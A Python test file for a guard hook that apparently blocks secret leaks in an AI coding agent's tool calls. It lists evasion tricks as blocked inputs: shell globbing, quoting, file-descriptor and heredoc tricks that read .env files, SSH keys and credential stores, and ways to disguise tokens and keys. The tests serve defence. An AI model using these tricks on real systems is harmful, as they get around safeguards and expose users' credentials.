"""Regressions for red-team findings. Every secret here is fake and assembled at runtime."""
import base64
import contextlib
import io
import json
from pathlib import Path
import subprocess
import sys
import tempfile
import unittest

SCRIPTS = Path(__file__).resolve().parents[1] / 'scripts'
sys.path.insert(0, str(SCRIPTS))
import guard

TOKEN = 'gh' + 'p_' + 'A1b2C3d4' * 5
SK, FX = 's' + 'k-', 'f' + 'x-'
HEADER, FOOTER = '-----BEGIN RSA ' + 'PRIVATE KEY-----', '-----END RSA ' + 'PRIVATE KEY-----'
BODY = [base64.b64encode(bytes([0x30, 0x82, 0x04, 0xa4]) + bytes(range(i, i + 44))).decode() for i in range(3)]
CERT = '-----BEGIN CERTIFICATE-----\n' + '\n'.join(BODY) + '\n-----END CERTIFICATE-----\n'


class RedTeamTests(unittest.TestCase):
    def setUp(self):
        directory = tempfile.TemporaryDirectory()
        self.addCleanup(directory.cleanup)
        self.cwd = Path(directory.name)

    def tool(self, name, **tool_input):
        return guard.decide({'hook_event_name': 'PreToolUse', 'tool_name': name,
                             'tool_input': tool_input, 'cwd': str(self.cwd)})

    def blocked(self, name, cases, key):
        for case in cases:
            with self.subTest(case=case):
                self.assertIsNotNone(self.tool(name, **{key: case}))

    def allowed(self, name, cases, key):
        for case in cases:
            with self.subTest(case=case):
                self.assertIsNone(self.tool(name, **{key: case}))

    def test_shell_tricks_that_read_secrets_files(self):
        self.blocked('Bash', [
            'cat .e?v', 'cat .[e]nv', 'cat .*', 'head -50 .en*', 'cat ~/.ssh/*', "cat .e$'n'v",
            'cat 0<>.env', 'exec 3<>.env; cat <&3', "xargs cat <<'EOF'\n.env\nEOF",
            'while read f; do cat "$f"; done <<EOF\n.env\nEOF', "ssh prod <<'EOF'\ncat /srv/app/.env\nEOF",
            'cat ~/.ssh/id_rsa_work', 'cat certs/server.key', 'cat ~/.git-credentials', 'cat .envrc', 'cat ~/.kube/config',
            'ssh -i ~/.ssh/id_ed25519 prod cat .env', 'grep -f .env notes.txt', 'git commit -F .env',
            'cp .env.example .env && cat .env', 'ls -la .env; cat .env',
        ], 'command')

    def test_secrets_file_names(self):
        self.blocked('Read', ['/r/.env~', '/r/.env copy', '/r/.env_old', '/r/prod.env', '/r/.envrc',
                              'C:\\r\\.env.', 'C:\\r\\.env::$DATA', 'C:\\r\\.env ', '/h/.ssh/deploy_key',
                              '/h/.git-credentials', '/h/.kube/config', '/h/.docker/config.json', 'missing.key'], 'file_path')
        (self.cwd / 'bom.pem').write_bytes(b'\xef\xbb\xbf' + CERT.encode())
        (self.cwd / 'bundle.pem').write_text('# Issuer: Example Root\n' + CERT)
        (self.cwd / 'tls.key').write_text('\n'.join([HEADER, *BODY, FOOTER]))
        self.allowed('Read', ['/h/.ssh/known_hosts', '/h/.ssh/config', '/r/.env.defaults', 'bom.pem', 'bundle.pem'],
                     'file_path')
        self.blocked('Read', ['tls.key'], 'file_path')

    def test_search_and_web_tools(self):
        self.assertIsNotNone(self.tool('Grep', pattern='.', path='.env'))
        self.assertIsNotNone(self.tool('Grep', pattern='.', path='.', glob='.env*'))
        self.assertIsNotNone(self.tool('WebFetch', url=f'https://x.test/?k={TOKEN}', prompt='x'))
        # Claude Code ignores a replacement whose shape differs from the tool's result, so keys and types must match.
        grep = {'mode': 'content', 'numFiles': 1, 'filenames': ['app/settings.py'],
                'content': f'app/settings.py:1:T={TOKEN}', 'numLines': 1}
        fetch = {'bytes': 120, 'code': 200, 'codeText': 'OK', 'result': f'token: {TOKEN}',
                 'durationMs': 40, 'url': 'https://x.test/'}
        for tool, response in (('Grep', grep), ('WebFetch', fetch)):
            with self.subTest(tool=tool), contextlib.redirect_stdout(io.StringIO()) as output:
                guard.check_output({'tool_name': tool, 'tool_response': response}, False)
                self.assertNotIn(TOKEN, output.getvalue())
                result = json.loads(output.getvalue())['hookSpecificOutput']['updatedToolOutput']
                self.assertEqual(response.keys(), result.keys())
                self.assertEqual([type(v) for v in response.values()], [type(v) for v in result.values()])
                self.assertIn('withheld', json.dumps(result))

    def grep_output(self, content, mode='content', path=None):
        event = {'tool_name': 'Grep', 'cwd': str(self.cwd), 'tool_input': {'pattern': 'x', 'path': path or str(self.cwd)},
                 'tool_response': {'mode': mode, 'numFiles': 1, 'filenames': [], 'content': content, 'numLines': 1}}
        with contextlib.redirect_stdout(io.StringIO()) as output:
            guard.check_output(event, False)
        return output.getvalue()

    def test_grep_results_from_secrets_files(self):
        fake = ''.join(['Tr0ub4dor', '-correct', '-horse-91'])
        withheld = [
            f'{self.cwd}/.env:2:DATABASE_URL=postgres://app:{fake}@db:5432/app',
            f'{self.cwd}/src/app.py:1:import os\n{self.cwd}/config/prod.env-3-SMTP_PASS={fake}',
            f'{self.cwd}/.envrc:REDIS_URL=redis://:{fake}@cache:6379',
            'C:\\r\\certs\\server.key:2:' + BODY[1],
            '\n'.join(f'{i}:{TOKEN[i * 8 - 8:i * 8]}' for i in range(1, 6)),  # a token split over numbered lines
            '\n'.join(f'notes.txt:{i}:{TOKEN[i * 8 - 8:i * 8]}' for i in range(1, 6)),
        ]
        for content in withheld:
            with self.subTest(content=content):
                output = self.grep_output(content)
                self.assertIn('withheld', output)
                self.assertNotIn(fake, output)
        (self.cwd / 'settings.yaml').write_text('tls.key: /etc/tls/server.key\n')
        self.assertEqual('', self.grep_output(f'{self.cwd}/.env\n{self.cwd}/certs/server.key', 'files_with_matches'))
        self.assertEqual('', self.grep_output(f'{self.cwd}/.env:3', 'count'))
        self.assertEqual('', self.grep_output('tls.key: /etc/tls/server.key', path='settings.yaml'))
        self.assertEqual('', self.grep_output(f'{self.cwd}/.env.example:2:DATABASE_URL=postgres://localhost/app\n'
                                              f'{self.cwd}/src/db.py:7:url = os.environ["DATABASE_URL"]  # see .env: local only'))

    def test_words_run_together_are_not_tokens(self):
        prefix = 'gh' + chr(112) + '_'
        self.allowed('Write', [
            prefix + ' immediately followed by thirty six letters and digits marks a classic GitHub token',
            'Classic tokens start with ' + prefix + '\nfollowed by base62 characters, and fine-grained ones differ',
        ], 'content')
        self.blocked('Write', [' '.join(TOKEN[i:i + 8] for i in range(0, len(TOKEN), 8)),
                               '\n'.join(TOKEN[i:i + 6] for i in range(0, len(TOKEN), 6))], 'content')

    def test_disguised_secrets(self):
        quoted = lambda lines, end: '\n'.join(f'"{line}\\n"{end}' for line in lines)
        self.blocked('Write', [
            f"T = '{TOKEN[:4]}' + '{TOKEN[4:]}'",
            f"T = ''.join(['{TOKEN[:4]}', '{TOKEN[4:]}'])",
            "t = `${'" + TOKEN[:4] + "'}${'" + TOKEN[4:] + "'}`",
            '\u00ad'.join(TOKEN), '\u2063'.join(TOKEN), '\ufe0f'.join(TOKEN),
            "echo -e '" + ''.join(f'\\0{ord(c):03o}' for c in TOKEN) + "'",
            'String KEY =\n' + quoted([HEADER, *BODY, FOOTER], ' +'),
            'KEY = (\n' + quoted([HEADER, *BODY, FOOTER], '') + '\n)',
            '\n'.join(f'{i:6d}\t{line}' for i, line in enumerate([HEADER, *BODY, FOOTER], 1)),
            HEADER + '\n\n' + '\n'.join(BODY) + '\n' + FOOTER,
            TOKEN + 'xxxxxxxx',
            SK + 'proj-' + 'Ab3' * 15,
        ], 'content')

    def test_placeholders_and_ordinary_text(self):
        self.allowed('Write', [
            'GITHUB_TOKEN=' + 'gh' + 'p_' + 'x' * 36,
            'OPENAI_API_KEY=' + SK + 'proj-' + 'x' * 40,
            'STRIPE_SECRET_KEY=' + 'sk_' + 'live_' + 'x' * 24,
            'SLACK_BOT_TOKEN=' + 'xo' + 'xb-' + 'your-bot-token-goes-here',
            'ANTHROPIC_API_KEY=' + SK + 'ant-api03-' + 'x' * 24,
            'AWS_ACCESS_KEY_ID=' + 'AK' + 'IA' + 'IOSFODNN7' + 'EXAMPLE',
            'Note: ' + SK + 'learn pipelines can be serialised with joblib and reloaded later.',
            'pem = "' + HEADER + '\\n" + body + "\\n' + FOOTER + '"',
        ], 'content')
        self.allowed('Bash', ['git checkout -b ' + SK + '1423-add-retry-logic-to-payment-webhook',
                              'git checkout -b ' + FX + 'login-redirect-loop-on-safari-ios-17'], 'command')

    def test_harmless_commands_that_mention_secrets_files(self):
        self.allowed('Bash', [
            'cp .env.example .env && npm install', '[ -f .env ] || cp .env.example .env',
            "grep -qxF '.env' .gitignore || echo '.env' >> .gitignore", 'test -f .env && echo exists',
            'git commit -m "chore: stop tracking .env"', 'git rm --cached .env', 'git check-ignore -v .env',
            'git ls-files --error-unmatch .env', 'git log --all --oneline -- .env',
            'git -C app rm --cached .env',
            'git -C app commit -m "chore: stop tracking .env"',
            'git -C app check-ignore -v .env',
            'git -C app log --oneline -- .env',
            'ls -la .env', "stat -c '%a' ~/.ssh/id_ed25519", 'chmod 600 ~/.ssh/id_ed25519', 'rm -f .env.local',
            'wc -l .env', 'ssh -i ~/.ssh/id_ed25519 -T git@github.com', "ssh-keygen -t ed25519 -f ~/.ssh/id_ed25519 -N ''",
            'ssh-add ~/.ssh/id_ed25519', 'node --env-file=.env server.js', 'docker compose --env-file .env.production up -d',
            "rg -n '\\.env' src/", 'openssl req -x509 -newkey rsa:2048 -nodes -keyout key.pem -out cert.pem',
            'mkcert -key-file key.pem -cert-file cert.pem localhost',
        ], 'command')
        self.blocked('Bash', [
            'git -C app show HEAD:.env',
        ], 'command')

    def test_git_records_secrets_files(self):
        def git(*args):
            subprocess.run(['git', *args], cwd=self.cwd, check=True, capture_output=True)

        git('init', '-q')
        git('config', 'user.email', 't@example.test')
        git('config', 'user.name', 't')
        (self.cwd / 'README.md').write_text('x\n')
        git('add', '.')
        git('commit', '-qm', 'init')
        settings = self.cwd / '.claude' / 'settings.json'
        settings.parent.mkdir()
        settings.write_text(json.dumps({'fixture': TOKEN}))
        self.blocked('Bash', ['git add -A && git commit -m wip && git push', 'git add --all .'], 'command')
        settings.unlink()
        env = self.cwd / '.env'
        env.write_text('PORT=3000\n')
        self.assertEqual('sensitive-file', self.tool('Bash', command='git add -A')[0])
        (self.cwd / '.gitignore').write_text('.env\n')
        self.assertIsNone(self.tool('Bash', command='git add -A'))
        (self.cwd / '.gitignore').unlink()
        git('add', '.env')
        git('commit', '-qm', 'tracked on purpose')
        self.assertIsNone(self.tool('Bash', command='git add -A'))  # unchanged tracked file
        env.unlink()
        self.assertIsNone(self.tool('Bash', command='git add -A'))  # deleting it

    def test_git_dash_c_checks_the_named_worktree(self):
        nested = self.cwd / 'nested'
        nested.mkdir()

        def git(*args):
            subprocess.run(['git', '-C', str(nested), *args], check=True, capture_output=True)

        git('init', '-q')
        git('config', 'user.email', 't@example.test')
        git('config', 'user.name', 't')
        (nested / 'README.md').write_text('x\n')
        git('add', '.')
        git('commit', '-qm', 'init')
        settings = nested / '.claude' / 'settings.json'
        settings.parent.mkdir()
        settings.write_text(json.dumps({'fixture': TOKEN}))

        self.assertEqual('github-token', self.tool('Bash', command=f'git -C {nested} add -A')[0])
        self.assertEqual('github-token', self.tool('Bash', command=f'git -C{nested} add -A')[0])
        git('add', '-A')
        git('commit', '-qm', 'add settings')
        self.assertIsNotNone(self.tool('Bash', command=f'git -C {nested} push'))

        settings.unlink()
        git('add', '-A')
        git('commit', '-qm', 'remove settings')
        self.assertIsNone(self.tool('Bash', command=f'git -C {nested} add -A'))
        self.assertIsNone(self.tool('Bash', command=f'git -C {nested} push'))

    def test_internal_errors_fail_closed(self):
        nested = '[' * 3000 + json.dumps(TOKEN) + ']' * 3000

        def run(event):
            return subprocess.run([sys.executable, str(SCRIPTS / 'guard.py')], input=event,
                                  capture_output=True, text=True, timeout=60)

        pre = run('{"hook_event_name": "PreToolUse", "tool_name": "mcp__db__q", "tool_input": {"q": ' + nested + '}}')
        self.assertEqual(2, pre.returncode)
        post = run('{"hook_event_name": "PostToolUse", "tool_name": "mcp__db__q", "tool_response": ' + nested + '}')
        self.assertEqual(0, post.returncode)
        self.assertNotIn(TOKEN, post.stdout)
        self.assertIn('updatedMCPToolOutput', json.loads(post.stdout)['hookSpecificOutput'])
        bash = run('{"hook_event_name": "PostToolUse", "tool_name": "Bash", "tool_response": ' + nested + '}')
        self.assertNotIn(TOKEN, bash.stdout)
        self.assertIsInstance(json.loads(bash.stdout)['hookSpecificOutput']['updatedToolOutput'], dict)
        self.assertIsNone(self.tool('Read', file_path=123))


if __name__ == '__main__':
    unittest.main()
